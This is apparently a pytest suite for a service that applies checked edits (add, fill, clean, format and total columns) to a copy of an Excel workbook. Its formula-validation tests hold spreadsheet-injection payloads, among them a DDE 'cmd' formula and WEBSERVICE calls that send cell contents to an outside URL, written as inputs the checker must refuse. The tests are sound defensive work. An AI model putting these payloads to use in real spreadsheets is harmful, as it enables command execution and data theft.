"""Edits to a workbook are a fixed set of checked operations on a copy (#1294).

Feedback: "I wish the tool had a way to create or directly modify the
spreadsheets rather than having to introduce coding myself." These cover what
each operation writes, that the rest of the workbook is left alone, what a
formula may contain, and the size limits.
"""

import io
import zipfile

import openpyxl
import pytest
from openpyxl.chart import BarChart, Reference
from openpyxl.styles import Font

from app.services import spreadsheet_edits as se
from app.services.spreadsheet_edits import CellWrite, EditError, SheetEdit, apply_edits, check_formula

ROWS = [("Salaries", 1000, 300, 50), ("Students", 2000, 0, 25.5), ("Equipment", 0, 0, 0)]


def _book(rows=ROWS, *, notes=True, title_row=False) -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Budget"
    if title_row:
        ws.append(["FY26 budget request"])
        ws.append([])
    ws.append(["Item", "Personnel", "Fringe", "Travel"])
    for cell in ws[ws.max_row]:
        cell.font = Font(bold=True)
    for row in rows:
        ws.append(list(row))
    if notes:
        other = wb.create_sheet("Notes")
        other["A1"] = "keep me"
        other["A1"].font = Font(italic=True, color="FF0000")
        other["B2"] = "=SUM(Budget!B2:B4)"
        other["C3"] = 0.25
        other["C3"].number_format = "0.0%"
        other.column_dimensions["A"].width = 42
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


def _edit(data, *ops, sheet="Budget", header_row=None):
    result = apply_edits(data, list(ops), sheet=sheet, header_row=header_row)
    return result, openpyxl.load_workbook(io.BytesIO(result.data))


def _error(data, *ops, sheet="Budget", header_row=None) -> EditError:
    with pytest.raises(EditError) as raised:
        apply_edits(data, list(ops), sheet=sheet, header_row=header_row)
    return raised.value


def test_a_total_column_is_a_formula_on_every_row_and_nothing_else_changes():
    data = _book()
    result, wb = _edit(data, SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Fringe}+{travel}"))
    ws = wb["Budget"]
    assert [ws.cell(row=r, column=5).value for r in range(1, 5)] == ["Total", "=B2+C2+D2", "=B3+C3+D3", "=B4+C4+D4"]
    assert ws["E2"].data_type == "f" and ws["E1"].font.bold  # the header looks like its neighbours
    assert [(row[0].value, row[1].value) for row in ws.iter_rows(min_row=2, max_row=4)] == [(r[0], r[1]) for r in ROWS]
    notes = wb["Notes"]
    assert notes["A1"].value == "keep me" and notes["A1"].font.italic and notes["A1"].font.color.rgb == "00FF0000"
    assert notes["B2"].value == "=SUM(Budget!B2:B4)" and notes["C3"].number_format == "0.0%"
    assert notes.column_dimensions["A"].width == 42
    assert result.summaries == [
        "Sheet “Budget”: add column E “Total” with the formula =B2+C2+D2 on row 2 and the same for each row's own "
        "cells in rows 2–4"
    ]
    assert result.header_row == 1 and result.columns == ["A “Item”", "B “Personnel”", "C “Fringe”", "D “Travel”"]
    assert [(c.cell, c.before, c.after, c.kind) for c in result.cells] == [
        ("E1", "", "Total", "value"), ("E2", "", "=B2+C2+D2", "formula"),
        ("E3", "", "=B3+C3+D3", "formula"), ("E4", "", "=B4+C4+D4", "formula"),
    ]
    # The bytes handed in are the original: they are not what was edited.
    assert openpyxl.load_workbook(io.BytesIO(data))["Budget"].max_column == 4


def test_a_formula_names_columns_that_exist():
    error = _error(_book(), SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Supplies}"))
    assert "There is no column “Supplies” in row 1" in str(error)
    assert "B “Personnel”" in error.hint and "D “Travel”" in error.hint


@pytest.mark.parametrize("formula,said", [
    ('=WEBSERVICE("http://example.com/x")', "uses WEBSERVICE"),
    ('=HYPERLINK("http://example.com","open")', "uses HYPERLINK"),
    ('=INDIRECT("A1")', "uses INDIRECT"),
    ("=cmd|' /C calc'!A0", "not a sheet of this workbook"),
    ("=cmd|A0", "contains “|”"),
    ("=[other.xlsx]Sheet1!A1", "refers to “Sheet1”"),
    ("=[other.xlsx]Budget!A1", "contains “[”"),
    ("='C:\\x\\[b.xlsx]S'!A1", "not a sheet of this workbook"),
    ("=Payroll!A1", "refers to “Payroll”"),
    ("=SUM(A1", "brackets"),
    ("=SUM(A1))", "brackets"),
    ("=A1;B1", "contains “;”"),
    ('="abc', "never closed"),
    ("=@SUM(A1)", "contains “@”"),
    ("={1,2}", "contains “{”"),
    ("=A1\n+B1", "not allowed"),
    ("SUM(A1)", "starts with ="),
    ("=", "starts with ="),
    ("=1+" + "1+" * 300 + "1", "characters long"),
])
def test_a_formula_that_reaches_outside_the_workbook_or_is_malformed_is_refused(formula, said):
    with pytest.raises(EditError) as raised:
        check_formula(formula, ["Budget", "Notes"])
    assert said in str(raised.value)


@pytest.mark.parametrize("formula,stored", [
    ('=IF(B2>0,"yes (ok); fine","no")', '=IF(B2>0,"yes (ok); fine","no")'),
    ("=Notes!A1+1", "=Notes!A1+1"),
    ("='Budget'!B2*2", "='Budget'!B2*2"),
    ("=ROUND(SUM($B$2:B4)/3, 2)", "=ROUND(SUM($B$2:B4)/3, 2)"),
    ("=B2*10%", "=B2*10%"),
    ("=XLOOKUP(A2,A:A,B:B)", "=_xlfn.XLOOKUP(A2,A:A,B:B)"),
    ("=_xlfn.XLOOKUP(A2,A:A,B:B)", "=_xlfn.XLOOKUP(A2,A:A,B:B)"),
    ('=ifs(B2>1,"IFS(x)",TRUE,"")', '=_xlfn.IFS(B2>1,"IFS(x)",TRUE,"")'),
])
def test_arithmetic_over_this_workbooks_cells_is_stored_as_written(formula, stored):
    assert check_formula(formula, ["Budget", "Notes"]) == stored


def test_a_value_that_starts_with_an_equals_sign_is_stored_as_text_never_as_a_formula():
    result, wb = _edit(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="F2", value='=HYPERLINK("http://x","y")')]))
    cell = wb["Budget"]["F2"]
    assert cell.data_type == "s" and cell.value == '=HYPERLINK("http://x","y")'
    sheet_xml = zipfile.ZipFile(io.BytesIO(result.data)).read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in sheet_xml
    assert any("written as text, not as a formula" in note for note in result.notes)


def test_fill_column_replaces_or_fills_only_the_gaps():
    data = _book([("a", 1, None, 5), ("b", 2, 7, 6)])
    _result, wb = _edit(data, SheetEdit(op="fill_column", column="Fringe", value=0, only_blank=True))
    assert [wb["Budget"][f"C{r}"].value for r in (2, 3)] == [0, 7]
    result, wb = _edit(data, SheetEdit(op="fill_column", column="fringe", formula="=ROUND({Personnel}*0.3,2)"))
    assert [wb["Budget"][f"C{r}"].value for r in (1, 2, 3)] == ["Fringe", "=ROUND(B2*0.3,2)", "=ROUND(B3*0.3,2)"]
    assert "replacing what is there" in result.summaries[0]
    assert [(c.cell, c.before) for c in result.cells] == [("C2", ""), ("C3", "7")]
    assert "no empty cells" in str(_error(_book(), SheetEdit(op="fill_column", column="Fringe", value=1, only_blank=True)))
    assert "needs a formula or a value" in str(_error(_book(), SheetEdit(op="fill_column", column="Fringe")))
    both = _error(_book(), SheetEdit(op="fill_column", column="Fringe", value=1, formula="=1"))
    assert "not both" in str(both)


def test_rename_and_the_header_rules():
    result, wb = _edit(_book(), SheetEdit(op="rename_column", column="Travel", header="  Travel   (domestic) "))
    assert wb["Budget"]["D1"].value == "Travel (domestic)"
    assert result.summaries == ["Sheet “Budget”: rename column D from “Travel” to “Travel (domestic)”"]
    assert "already a column headed “fringe”" in str(_error(_book(), SheetEdit(op="rename_column", column="Travel", header="fringe")))
    assert "already a column headed “TRAVEL”" in str(_error(_book(), SheetEdit(op="add_column", header="TRAVEL", value=1)))
    assert "needs a header" in str(_error(_book(), SheetEdit(op="add_column", header="  ")))
    assert "limited to 100" in str(_error(_book(), SheetEdit(op="add_column", header="x" * 101)))


def test_headers_that_repeat_are_addressed_by_letter():
    wb = openpyxl.Workbook()
    wb.active.append(["Name", "Amount", "Amount"])
    wb.active.append(["a", 1, 2])
    out = io.BytesIO()
    wb.save(out)
    error = _error(out.getvalue(), SheetEdit(op="format_column", column="Amount", format="currency"), sheet=None)
    assert "2 columns are headed “Amount”" in str(error) and error.hint == "Say which by its letter: B or C."
    _result, book = _edit(out.getvalue(), SheetEdit(op="format_column", column="C", format="currency"), sheet=None)
    assert book.active["C2"].number_format == '"$"#,##0.00' and book.active["B2"].number_format == "General"


def test_set_cells_writes_clears_and_refuses_what_it_cannot_address():
    result, wb = _edit(_book(), SheetEdit(op="set_cells", cells=[
        CellWrite(cell="b2", value=1500), CellWrite(cell="$A$4", value=""), CellWrite(cell="F1", value="Note"),
        CellWrite(cell="E5", formula="=SUM(B2:B4)"), CellWrite(cell="F2", value=True),
    ]))
    ws = wb["Budget"]
    assert (ws["B2"].value, ws["A4"].value, ws["F1"].value, ws["E5"].value, ws["F2"].value) == (1500, None, "Note", "=SUM(B2:B4)", True)
    assert {c.cell: (c.before, c.after) for c in result.cells}["B2"] == ("1000", "1500")
    assert {c.cell: (c.before, c.after) for c in result.cells}["A4"] == ("Equipment", "")
    assert "not a cell address" in str(_error(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="Total", value=1)])))
    assert "outside" in str(_error(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="A999999", value=1)])))
    assert "needs the cells" in str(_error(_book(), SheetEdit(op="set_cells")))
    many = [CellWrite(cell=f"F{n}", value=n) for n in range(1, se.MAX_CELLS_PER_SET + 2)]
    assert "at most 500 cells" in str(_error(_book(), SheetEdit(op="set_cells", cells=many)))
    long_text = _error(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="F2", value="x" * 2001)]))
    assert "limited to 2,000 characters" in str(long_text)


def test_a_merged_cell_is_not_written():
    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active.merge_cells("F2:G3")
    out = io.BytesIO()
    wb.save(out)
    error = _error(out.getvalue(), SheetEdit(op="set_cells", cells=[CellWrite(cell="G3", value=1)]))
    assert "Cell G3 is part of a merged range" in str(error)


def test_format_column_sets_the_number_format_of_the_rows_only():
    result, wb = _edit(_book(), SheetEdit(op="format_column", column="Personnel", format="currency", decimals=0),
                       SheetEdit(op="format_column", column="Travel", format="percent", decimals=1))
    ws = wb["Budget"]
    assert ws["B2"].number_format == '"$"#,##0' and ws["B1"].number_format == "General" and ws["B2"].value == 1000
    assert ws["D3"].number_format == "0.0%"
    assert all(c.kind == "format" for c in result.cells) and len(result.cells) == 6
    assert any("2000%" in note for note in result.notes)
    assert "between 0 and 6" in str(_error(_book(), SheetEdit(op="format_column", column="Travel", format="number", decimals=9)))
    assert "needs a format" in str(_error(_book(), SheetEdit(op="format_column", column="Travel")))


def test_clean_column_tidies_text_and_turns_written_amounts_into_numbers():
    data = _book([("  Salaries ", " $1,200.50 ", 1, 1), ("a   b", "(500)", 1, 1), ("ok", "02134", 1, 1), ("x", "12%", 1, 1),
                  ("y", 7, 1, 1), ("z", "=1+1", 1, 1)], notes=False)
    result, wb = _edit(data, SheetEdit(op="clean_column", column="Personnel", clean=["trim", "to_number"]),
                       SheetEdit(op="clean_column", column="Item", clean=["collapse_spaces", "upper"]))
    ws = wb["Budget"]
    assert [ws[f"B{r}"].value for r in range(2, 8)] == [1200.5, -500, "02134", 0.12, 7, "=1+1"]
    assert ws["B2"].number_format == '"$"#,##0.00' and ws["B5"].number_format == "0%"
    assert [ws[f"A{r}"].value for r in range(2, 5)] == ["SALARIES", "A B", "OK"]
    assert "3 cells changed" in result.summaries[0]
    nothing = _error(data, SheetEdit(op="clean_column", column="Fringe", clean=["trim"]))
    assert "needed cleaning" in str(nothing)
    assert "needs the fixes" in str(_error(data, SheetEdit(op="clean_column", column="Fringe")))


def test_text_that_only_changes_type_is_still_a_change():
    data = _book([("a", "5", 1, 1)], notes=False)
    result, wb = _edit(data, SheetEdit(op="clean_column", column="Personnel", clean=["to_number"]))
    assert wb["Budget"]["B2"].value == 5
    assert [(c.cell, c.before, c.after) for c in result.cells] == [("B2", "5 (text)", "5 (number)")]


def test_a_total_row_sums_the_rows_above_and_keeps_their_format():
    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    for row in range(2, 5):
        wb.active[f"B{row}"].number_format = '"$"#,##0'
    out = io.BytesIO()
    wb.save(out)
    result, book = _edit(out.getvalue(), SheetEdit(op="add_total_row", columns=["Personnel", "Travel"]))
    ws = book["Budget"]
    assert (ws["A5"].value, ws["B5"].value, ws["C5"].value, ws["D5"].value) == ("Total", "=SUM(B2:B4)", None, "=SUM(D2:D4)")
    assert ws["B5"].number_format == '"$"#,##0'
    assert "add row 5 “Total” with =SUM() of rows 2–4" in result.summaries[0]
    assert any("already a total or subtotal" in note for note in result.notes)
    _result, book = _edit(out.getvalue(), SheetEdit(op="add_total_row", column="Fringe", function="average", label="Mean"))
    assert (book["Budget"]["A5"].value, book["Budget"]["C5"].value) == ("Mean", "=AVERAGE(C2:C4)")
    assert "needs the columns" in str(_error(out.getvalue(), SheetEdit(op="add_total_row")))


def test_operations_apply_in_order_and_a_later_one_can_use_an_earlier_ones_column():
    result, wb = _edit(
        _book(),
        SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Fringe}+{Travel}", format="currency"),
        SheetEdit(op="add_column", header="Share", formula="={Total}/SUM({Total})"),
        SheetEdit(op="add_total_row", columns=["Total"]),
    )
    ws = wb["Budget"]
    assert ws["E3"].number_format == '"$"#,##0.00' and ws["F3"].value == "=E3/SUM(E3)"
    assert ws["E5"].value == "=SUM(E2:E4)" and ws["E5"].number_format == '"$"#,##0.00'
    assert len(result.summaries) == 3


def test_nothing_is_returned_when_any_operation_fails():
    error = _error(_book(), SheetEdit(op="add_column", header="Total", value=1),
                   SheetEdit(op="format_column", column="Missing", format="currency"))
    assert str(error).startswith("Operation 2 (format_column): There is no column “Missing”")


def test_a_header_row_below_a_title_is_asked_for_and_then_used():
    data = _book(title_row=True, notes=False)
    asked = _error(data, SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Fringe}"))
    assert "Which row of sheet “Budget” holds the column names is not certain" in str(asked)
    assert "text in the rows above it" in str(asked) and "Pass header_row" in asked.hint
    assert "row 1: FY26 budget request; row 3: Item | Personnel | Fringe | Travel" in asked.hint
    result, wb = _edit(data, SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Fringe}"), header_row=3)
    assert result.header_row == 3 and wb["Budget"]["E3"].value == "Total" and wb["Budget"]["E4"].value == "=B4+C4"
    assert wb["Budget"]["A1"].value == "FY26 budget request"
    forced, wb = _edit(data, SheetEdit(op="add_column", header="Flag", value="x"), header_row=4)
    assert forced.header_row == 4 and wb["Budget"]["E4"].value == "Flag" and wb["Budget"]["E5"].value == "x"
    assert "Row 2 of sheet “Budget” is empty" in str(_error(data, SheetEdit(op="add_column", header="x"), header_row=2))


def test_blank_rows_inside_the_table_are_left_blank():
    data = _book([("a", 1, 1, 1), (None, None, None, None), ("b", 2, 2, 2)], notes=False)
    result, wb = _edit(data, SheetEdit(op="add_column", header="Total", formula="={Personnel}+{Fringe}"))
    assert [wb["Budget"][f"E{r}"].value for r in (2, 3, 4)] == ["=B2+C2", None, "=B4+C4"]
    assert "2 rows from 2 to 4 (blank rows skipped)" in result.summaries[0]


def test_the_sheet_must_be_chosen_exist_and_be_unprotected():
    data = _book()
    choose = _error(data, SheetEdit(op="add_column", header="x"), sheet=None)
    assert str(choose) == "Say which sheet to edit." and "“Budget”, “Notes”" in choose.hint
    assert "There is no sheet “Payroll”" in str(_error(data, SheetEdit(op="add_column", header="x"), sheet="Payroll"))
    _result, wb = _edit(_book(notes=False), SheetEdit(op="add_column", header="x", value=1), sheet=None)
    assert wb.active["E1"].value == "x"
    book = openpyxl.load_workbook(io.BytesIO(data))
    book["Budget"].protection.sheet = True
    out = io.BytesIO()
    book.save(out)
    assert "is protected" in str(_error(out.getvalue(), SheetEdit(op="add_column", header="x", value=1)))


def test_an_edit_that_changes_nothing_says_so():
    error = _error(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="B2", value=1000)]))
    assert "change nothing" in str(error)


def test_limits_on_operations_sheet_size_cells_changed_and_file_size(monkeypatch):
    data = _book()
    op = SheetEdit(op="add_column", header="x", value=1)
    assert "at most 20 operations; this has 21" in str(_error(data, *[op] * 21))
    assert "no operations" in str(_error(data))
    monkeypatch.setattr(se, "MAX_CELLS_CHANGED", 3)
    assert "change more than 3 cells" in str(_error(data, op))
    monkeypatch.setattr(se, "MAX_CELLS_CHANGED", 50_000)
    monkeypatch.setattr(se, "MAX_SHEET_ROWS", 3)
    too_large = _error(data, op)
    assert "too large to edit here: 4 rows by 4 columns" in str(too_large)
    monkeypatch.setattr(se, "MAX_SHEET_ROWS", 20_000)
    monkeypatch.setattr(se, "MAX_SHEET_COLUMNS", 4)
    assert "already has 4 columns, the most chat can edit" in str(_error(data, op))
    monkeypatch.setattr(se, "MAX_SHEET_COLUMNS", 200)
    monkeypatch.setattr(se, "MAX_UNPACKED_BYTES", 100)
    assert "too large to edit here once unpacked" in str(_error(data, op))
    monkeypatch.setattr(se, "MAX_FILE_BYTES", 100)
    assert "chat edits workbooks up to" in str(_error(data, op))


def test_a_file_that_is_not_a_workbook_or_has_macros_is_refused():
    op = SheetEdit(op="add_column", header="x", value=1)
    assert "not a readable .xlsx workbook" in str(_error(b"Item,Amount\na,1\n", op))
    with_macros = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(_book())) as source, zipfile.ZipFile(with_macros, "w") as target:
        for item in source.infolist():
            target.writestr(item, source.read(item.filename))
        target.writestr("xl/vbaProject.bin", b"macro")
    assert "contains macros" in str(_error(with_macros.getvalue(), op))
    not_a_workbook = io.BytesIO()
    with zipfile.ZipFile(not_a_workbook, "w") as target:
        target.writestr("hello.txt", "hi")
    assert "could not be opened for editing" in str(_error(not_a_workbook.getvalue(), op))


def test_a_workbook_with_a_chart_is_edited_with_a_warning():
    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    chart = BarChart()
    chart.add_data(Reference(wb.active, min_col=2, min_row=1, max_row=4), titles_from_data=True)
    wb.active.add_chart(chart, "H2")
    out = io.BytesIO()
    wb.save(out)
    result, _wb = _edit(out.getvalue(), SheetEdit(op="add_column", header="x", value=1))
    assert len(result.warnings) == 1 and "charts, images or shapes" in result.warnings[0]
    assert apply_edits(_book(), [SheetEdit(op="add_column", header="x", value=1)], sheet="Budget").warnings == []


def test_renaming_the_header_of_an_excel_table_renames_the_tables_column_too():
    from openpyxl.worksheet.table import Table

    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active.add_table(Table(displayName="Costs", ref="A1:D4"))
    out = io.BytesIO()
    wb.save(out)
    _result, book = _edit(out.getvalue(), SheetEdit(op="rename_column", column="Travel", header="Trips"))
    table = book["Budget"].tables["Costs"]
    assert book["Budget"]["D1"].value == "Trips" and [c.name for c in table.tableColumns] == ["Item", "Personnel", "Fringe", "Trips"]
    assert table.ref == "A1:D4"
    cleared = _error(out.getvalue(), SheetEdit(op="set_cells", cells=[CellWrite(cell="B1", value="")]))
    assert "Cell B1 is the header of a table column" in str(cleared)
    formula = _error(out.getvalue(), SheetEdit(op="set_cells", cells=[CellWrite(cell="B1", formula="=1+1")]))
    assert "cannot hold a formula" in str(formula)


# ---------------------------------------------------------------------------
# What the card shows is what is saved (review of #1328)
# ---------------------------------------------------------------------------


def _save(wb) -> bytes:
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


@pytest.mark.parametrize("formula", ["=B2+C2", "={Personnel}+C2", "=SUM(B2:D2)", "=$B2*2", "=Notes!C3*{Personnel}"])
def test_a_column_formula_that_names_this_rows_cells_by_address_is_refused(formula):
    # =B2+C2 would be written unchanged on every row, each showing row 2's result.
    error = _error(_book(), SheetEdit(op="add_column", header="Total", formula=formula))
    assert "by its address" in str(error) and "the same on all of them" in str(error)
    assert "{Personnel}" in error.hint and "$B$1" in error.hint
    error = _error(_book(), SheetEdit(op="fill_column", column="Travel", formula=formula))
    assert "by its address" in str(error)


def test_a_column_formula_with_fixed_cells_says_it_is_the_same_on_every_row():
    result, wb = _edit(_book(), SheetEdit(op="add_column", header="Rate", formula="=Notes!$C$3*2"))
    assert [wb["Budget"][f"E{r}"].value for r in (2, 3, 4)] == ["=Notes!$C$3*2"] * 3
    assert "with the same formula =Notes!$C$3*2 on every row in rows 2–4" in result.summaries[0]
    result, wb = _edit(_book(), SheetEdit(op="add_column", header="Fringe rate", formula="={Fringe}/{Personnel}*B$2"))
    assert [wb["Budget"][f"E{r}"].value for r in (2, 3)] == ["=C2/B2*B$2", "=C3/B3*B$2"]
    assert "on row 2 and the same for each row's own cells" in result.summaries[0]
    # A single cell may name any cell.
    _result, wb = _edit(_book(), SheetEdit(op="set_cells", cells=[CellWrite(cell="F2", formula="=B2+C2")]))
    assert wb["Budget"]["F2"].value == "=B2+C2"


def test_braces_inside_quoted_text_are_left_as_text():
    _result, wb = _edit(_book(), SheetEdit(op="add_column", header="Label", formula='="{Item}: "&{Item}'))
    assert [wb["Budget"][f"E{r}"].value for r in (2, 3)] == ['="{Item}: "&A2', '="{Item}: "&A3']


def test_a_title_above_the_table_is_never_taken_for_the_header():
    # Review: "Prepared by | J. Doe" in row 1 was read as the header, so the
    # new header went into C1 and a value into the real header row.
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Budget"
    ws["A1"], ws["B1"] = "Prepared by", "J. Doe"
    ws.append([])
    ws.append(["Item", "Amount"])
    ws.append(["a", 1])
    ws.append(["b", 2])
    data = _save(wb)
    asked = _error(data, SheetEdit(op="add_column", header="Status", value="ok"))
    assert "not certain" in str(asked) and "row 1 looks like it, but the row under it is empty" in str(asked)
    assert "row 3: Item | Amount" in asked.hint
    result, book = _edit(data, SheetEdit(op="add_column", header="Status", value="ok"), header_row=3)
    assert (book["Budget"]["C1"].value, book["Budget"]["C3"].value, book["Budget"]["C4"].value) == (None, "Status", "ok")
    assert result.header_row == 3 and result.columns == ["A “Item”", "B “Amount”"]


@pytest.mark.parametrize("rows,said", [
    ([["Name", "Amount", 2024], ["a", 1, 2]], "holds numbers or dates as well as names"),
    ([["Name", None, "Amount"], ["a", 5, 1]], "column B has values under it but no name"),
])
def test_a_header_row_that_is_not_plainly_one_is_asked_for(rows, said):
    wb = openpyxl.Workbook()
    for row in rows:
        wb.active.append(row)
    assert said in str(_error(_save(wb), SheetEdit(op="add_column", header="x", value=1), sheet=None))


def test_a_header_row_the_apps_own_reading_disagrees_with_is_asked_for():
    op = SheetEdit(op="add_column", header="x", value=1)
    expected = {"Budget": ["Line", "Personnel", "Fringe", "Travel"]}
    with pytest.raises(EditError) as raised:
        apply_edits(_book(), [op], sheet="Budget", expected_headers=expected)
    assert "when Vandalizer read this file it took the column names to be “Line”" in str(raised.value)
    same = {"budget": ["Item", "Personnel", "Fringe", "Travel"], "Notes": ["anything"]}
    assert apply_edits(_book(), [op], sheet="Budget", expected_headers=same).header_row == 1


def test_a_duplicate_table_column_name_is_refused_on_set_cells():
    from openpyxl.worksheet.table import Table

    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active.add_table(Table(displayName="Costs", ref="A1:D4"))
    data = _save(wb)
    error = _error(data, SheetEdit(op="set_cells", cells=[CellWrite(cell="B1", value="fringe")]))
    assert "already has a column named “fringe”" in str(error)
    _result, book = _edit(data, SheetEdit(op="set_cells", cells=[CellWrite(cell="B1", value="Salary")]))
    assert [c.name for c in book.active.tables["Costs"].tableColumns][1] == "Salary"


def test_an_array_formula_is_described_not_shown_as_an_object():
    from openpyxl.worksheet.formula import ArrayFormula

    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active["F2"] = ArrayFormula("F2:F3", "=B2:B3*2")
    result, _wb = _edit(_save(wb), SheetEdit(op="set_cells", cells=[CellWrite(cell="F2", value=1)]), header_row=1)
    change = result.cells[0]
    assert change.before == "array formula =B2:B3*2 over F2:F3" and "object at" not in change.before
    assert change.flag == "this replaces an array formula that fills several cells"


def test_title_case_raises_lowercase_words_only_and_upper_keeps_the_length():
    data = _book([("mcdonald's", 1, 1, 1), ("NSF grant", 1, 1, 1), ("anne-marie", 1, 1, 1), ("ßtraße", 1, 1, 1)], notes=False)
    _result, wb = _edit(data, SheetEdit(op="clean_column", column="Item", clean=["title"]))
    # str.title() gave "Mcdonald'S" and "Nsf Grant"; a word already holding a capital is left as written.
    assert [wb["Budget"][f"A{r}"].value for r in range(2, 6)] == ["Mcdonald's", "NSF Grant", "Anne-Marie", "ßtraße"]
    _result, wb = _edit(data, SheetEdit(op="clean_column", column="Item", clean=["upper"]))
    # "ß".upper() is "SS": a cleaned cell never changes length.
    assert [wb["Budget"][f"A{r}"].value for r in range(2, 6)] == ["MCDONALD'S", "NSF GRANT", "ANNE-MARIE", "ßTRAßE"]


def test_to_number_flags_what_changes_meaning_and_leaves_long_digit_strings_as_text():
    data = _book([("a", "(500)", 1, 1), ("b", "12%", 1, 1), ("c", "1234567890123456", 1, 1), ("d", "1.50", 1, 1)], notes=False)
    result, wb = _edit(data, SheetEdit(op="clean_column", column="Personnel", clean=["to_number"]))
    ws = wb["Budget"]
    assert [ws[f"B{r}"].value for r in range(2, 6)] == [-500, 0.12, "1234567890123456", 1.5]
    assert ws["B5"].number_format == "0.00"
    # The cells whose meaning changes come first, so they are on the card.
    assert [(c.cell, c.flag) for c in result.cells[:2]] == [
        ("B2", "written in brackets: read as a negative number"),
        ("B3", "a percentage: stored as a fraction and shown as a percentage"),
    ]
    assert [(c.cell, c.kind, c.flag) for c in result.attention] == [("B4", "unchanged", "not a number: left as text")]


def test_text_with_mixed_formatting_is_left_as_it_is_and_shown():
    from openpyxl.cell.rich_text import CellRichText, TextBlock
    from openpyxl.cell.text import InlineFont

    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active["A2"] = CellRichText(["  Sala", TextBlock(InlineFont(b=True), "ries  ")])
    wb.active["A3"] = " Students "
    result, book = _edit(_save(wb), SheetEdit(op="clean_column", column="Item", clean=["trim"]))
    assert [c.cell for c in result.cells] == ["A3"]
    assert [(c.cell, c.flag) for c in result.attention] == [("A2", "text with mixed formatting (part bold or coloured): left as it is")]
    kept = openpyxl.load_workbook(io.BytesIO(result.data), rich_text=True).active["A2"].value
    assert type(kept).__name__ == "CellRichText" and str(kept) == "  Salaries  "


def test_a_total_row_never_puts_its_label_in_a_column_of_numbers_and_notes_numbers_stored_as_text():
    wb = openpyxl.Workbook()
    wb.active.append(["Year", "Amount"])
    wb.active.append([2024, 5])
    wb.active.append([2025, "7"])
    # Header row 1 holds text only; Year is a column of numbers.
    result, book = _edit(_save(wb), SheetEdit(op="add_total_row", columns=["Amount"]), sheet=None)
    assert (book.active["A4"].value, book.active["B4"].value) == (None, "=SUM(B2:B3)")
    assert any("no “Total” label" in note for note in result.notes)
    assert any("1 number stored as text (first in B3); SUM leaves it out" in note for note in result.notes)
    assert [(c.cell, c.flag) for c in result.attention] == [("B3", "a number stored as text: left out of the sum")]


def test_operation_errors_after_the_first_change_carry_their_number_even_at_the_column_limit(monkeypatch):
    monkeypatch.setattr(se, "MAX_SHEET_COLUMNS", 5)
    error = _error(_book(), SheetEdit(op="add_column", header="E", value=1), SheetEdit(op="add_column", header="F", value=1))
    assert str(error).startswith("Operation 2 (add_column): The sheet already has 5 columns")


def test_a_workbook_too_large_on_a_sheet_not_being_edited_is_refused_before_it_is_opened(monkeypatch):
    monkeypatch.setattr(se, "MAX_WORKBOOK_CELLS", 10)
    error = _error(_book(), SheetEdit(op="add_column", header="x", value=1))
    assert "holds 19 cells across its sheets; chat edits workbooks of up to 10" in str(error)


def _with_parts(data: bytes, parts: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as source, zipfile.ZipFile(out, "w") as target:
        for item in source.infolist():
            target.writestr(item, source.read(item.filename))
        for name, body in parts.items():
            target.writestr(name, body)
    return out.getvalue()


def test_every_package_part_openpyxl_does_not_write_back_is_named():
    parts = {
        "xl/threadedComments/threadedComment1.xml": b"<x/>", "xl/connections.xml": b"<x/>",
        "xl/queryTables/queryTable1.xml": b"<x/>", "xl/metadata.xml": b"<x/>", "xl/model/item.data": b"x",
        "customXml/item1.xml": b"<x/>", "xl/ctrlProps/ctrlProp1.xml": b"<x/>", "xl/activeX/activeX1.xml": b"<x/>",
        "xl/embeddings/oleObject1.bin": b"x", "xl/printerSettings/printerSettings1.bin": b"x",
        "xl/customProperty1.bin": b"x",
    }
    result, _wb = _edit(_with_parts(_book(), parts), SheetEdit(op="add_column", header="x", value=1))
    (warning,) = result.warnings
    for said in ("threaded comments", "data connections", "dynamic-array formulas", "a data model", "custom XML data",
                 "form controls", "embedded objects", "printer settings", "1 other part this editor does not know "
                 "(xl/customProperty1.bin)"):
        assert said in warning
    assert warning.endswith("which will be missing in the edited copy. The original file is kept.")


def test_a_comment_is_kept_without_a_warning():
    from openpyxl.comments import Comment

    wb = openpyxl.load_workbook(io.BytesIO(_book(notes=False)))
    wb.active["A2"].comment = Comment("check this", "me")
    result, book = _edit(_save(wb), SheetEdit(op="add_column", header="x", value=1))
    assert result.warnings == [] and book.active["A2"].comment.text == "check this"


@pytest.mark.parametrize("formula", [
    """='a"b'!A1&WEBSERVICE(A2)&'c"d'!A1""",
    """='a"b'!A1&WEBSERVICE("http://e/"&A2)&'c"d'!A1""",
    """='a""d'!A1&HYPERLINK("x")""",
])
def test_a_quoted_sheet_name_cannot_hide_a_function_in_what_looks_like_text(formula):
    # Review: with a sheet named a""d, reading the strings before the sheet
    # names took "b'!A1&WEBSERVICE(A2)&'c" for one string.
    with pytest.raises(EditError):
        check_formula(formula, ['a"b', 'c"d', 'a""d', "Budget"])


def cached_book() -> bytes:
    """A workbook as Excel saves it: two formulas with their results stored.

    The reader's own engine works =SUMPRODUCT(--(B2:B3>5),B2:B3) out as 0,
    where Excel stored 30.
    """
    import re

    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Data"
